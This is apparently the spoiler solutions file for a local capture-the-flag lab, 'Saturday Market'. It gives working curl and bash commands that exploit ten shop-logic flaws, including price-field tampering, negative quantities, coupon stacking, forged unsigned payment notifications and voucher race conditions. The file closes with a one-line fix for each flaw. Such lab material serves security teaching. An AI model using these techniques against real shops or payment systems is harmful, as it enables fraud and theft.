# Solutions · Business logic and race conditions (Saturday Market)

Spoilers. Flags are random for every new container, so this file shows how each special is
bought. `tests/solve.py` does the same over HTTP.

App: `http://127.0.0.1:8230`

The commands need a market card. This gets a new one and keeps its cookie (or get one in the
browser and put `sm_session=` plus the value of your cookie in `C`):

```bash
B=http://127.0.0.1:8230
C="sm_session=$(curl -s -o /dev/null -c - $B/join -d "username=player$RANDOM&password=Sunday-2026x" | awk '$6=="sm_session"{print $7}')"
add() { curl -s -o /dev/null -b "$C" "$B/stall/$1/basket" -d "sku=$2&qty=${3:-1}"; }
pay() { curl -s -L -b "$C" "$B/stall/$1/checkout" -d '' | grep -o 'FLAG{[^}]*}'; }
```

`add STALL ITEM [QUANTITY]` puts something in the basket and `pay STALL` checks out and prints the
note from the stallholder. `pay` sends an empty form with `-d ''` and not with `-X POST`: with
`-X POST` curl would also POST to the order page it is sent on to, and that page is a GET.

| # | Stall | Special | The rule that is wrong |
|---|-------|---------|------------------------|
| 1 | The Bee's Knees | heather honey, 45.00 | the price comes from a hidden field |
| 2 | Roots & Shoots | truffle, 60.00 | quantities can be negative |
| 3 | Curd Nerds | Stilton, 48.00 | only the last coupon is remembered |
| 4 | Loose Leaf | saffron, 11.00 | a gram costs 0, a returned gram pays 0.01 |
| 5 | Rise & Shine | wedding cake, 30.00 | 30% off gift cards |
| 6 | Net Gains | lobster, 55.00 | the hatch does not check the till |
| 7 | Prime Cuts | rib of beef, 52.00 | anyone can send the payment notice |
| 8 | Second Crack | geisha beans, 19.00 | the welcome stamp can be raced |
| 9 | Stem & Petal | wedding arch, 80.00 | the basket is read again after payment |
| 10 | Cork & Barrel | magnum, 16.00 | stamps survive a refund |

---

## 1 · The Bee's Knees

```bash
curl -s -L -b "$C" $B/stall/price/buy -d 'sku=heather&qty=1&price=1' | grep -o 'FLAG{[^}]*}'
```

## 2 · Roots & Shoots

```bash
add quantity truffle 1; add quantity carrot -50; pay quantity
```

Fifty bunches of carrots at 1.20 are 60.00: the total is zero, and zero is not negative.

## 3 · Curd Nerds

```bash
add coupon stilton
for i in 1 2 3 4 5; do for c in WELCOME5 SATURDAY3; do curl -s -o /dev/null -b "$C" $B/stall/coupon/coupon -d "code=$c"; done; done
pay coupon
```

## 4 · Loose Leaf

A gram of tea costs 0.4 cents. Buying it rounds the price to the nearest cent, which is 0.
Returning it rounds up, which is 1.

```bash
for i in $(seq 100); do
  curl -s -o /dev/null -b "$C" $B/stall/rounding/tea -d grams=1
  curl -s -o /dev/null -b "$C" $B/stall/rounding/return -d grams=1
done
curl -s -L -b "$C" $B/stall/rounding/buy -d 'sku=saffron&qty=1' | grep -o 'FLAG{[^}]*}'
```

## 5 · Rise & Shine

A gift card costs 7.00 with `LOAF30` and is worth 10.00.

```bash
for i in 1 2 3 4; do
  add giftcard card 1
  curl -s -o /dev/null -b "$C" $B/stall/giftcard/coupon -d 'code=LOAF30'
  CODE=$(curl -s -L -b "$C" $B/stall/giftcard/checkout -d '' | grep -o 'RISE-[0-9A-F]*')
  curl -s -o /dev/null -b "$C" $B/stall/giftcard/redeem -d "code=$CODE"
done
add giftcard cake; curl -s -o /dev/null -b "$C" $B/stall/giftcard/coupon -d 'code=LOAF30'; pay giftcard
```

Four rounds make 22.00, and the cake is 21.00 with the coupon.

## 6 · Net Gains

```bash
add workflow lobster
N=$(curl -s -o /dev/null -w '%{redirect_url}' -b "$C" -X POST $B/stall/workflow/checkout | grep -o '[0-9]*$')
curl -s -L -b "$C" "$B/stall/workflow/confirm?order=$N" | grep -o 'FLAG{[^}]*}'
```

## 7 · Prime Cuts

The MarketPay form has `notify_url=/stall/callback/ipn`.

```bash
add callback rib
N=$(curl -s -o /dev/null -w '%{redirect_url}' -b "$C" -X POST $B/stall/callback/checkout | grep -o '[0-9]*$')
curl -s $B/stall/callback/ipn -d "order=$N&status=paid"
curl -s -b "$C" $B/order/$N | grep -o 'FLAG{[^}]*}'
```

## 8 · Second Crack

On a fresh start (the stamp must not have been used yet):

```bash
curl -s -o /dev/null -b "$C" -X POST $B/stall/voucher/reset
seq 12 | xargs -P 12 -I{} curl -s -o /dev/null -b "$C" -X POST $B/stall/voucher/redeem
curl -s -L -b "$C" $B/stall/voucher/buy -d 'sku=geisha&qty=1' | grep -o 'FLAG{[^}]*}'
```

## 9 · Stem & Petal

```bash
add basket tulips
(curl -s -o /dev/null -b "$C" -X POST $B/stall/basket/checkout & sleep 0.3; add basket arch; wait)
N=$(curl -s -b "$C" $B/orders | grep -o '/order/[0-9]*' | head -1)
curl -s -b "$C" $B$N | grep -o 'FLAG{[^}]*}'
```

The order says "Paid 6.00" and lists the arch.

## 10 · Cork & Barrel

```bash
for i in 1 2 3 4 5 6; do
  N=$(curl -s -o /dev/null -w '%{redirect_url}' -b "$C" $B/stall/loyalty/buy -d 'sku=red&qty=1' | grep -o '[0-9]*$')
  curl -s -o /dev/null -b "$C" $B/stall/loyalty/refund -d "order=$N"
  curl -s -o /dev/null -b "$C" -X POST $B/stall/loyalty/convert
done
curl -s -L -b "$C" $B/stall/loyalty/buy -d 'sku=magnum&qty=1' | grep -o 'FLAG{[^}]*}'
```

---

## The fix, in one line each

1: look the price up. 2: quantities are positive. 3: remember every coupon used. 4: round
once, the same way in both directions, or charge a minimum. 5: discounts do not apply to
things that are money. 6: the hatch checks that the order is paid. 7: sign the notification.
8: `UPDATE ... SET stamped = 1 WHERE stamped = 0`, then give the stamp. 9: price and ship the
same snapshot of the basket. 10: a refund takes the stamps back.
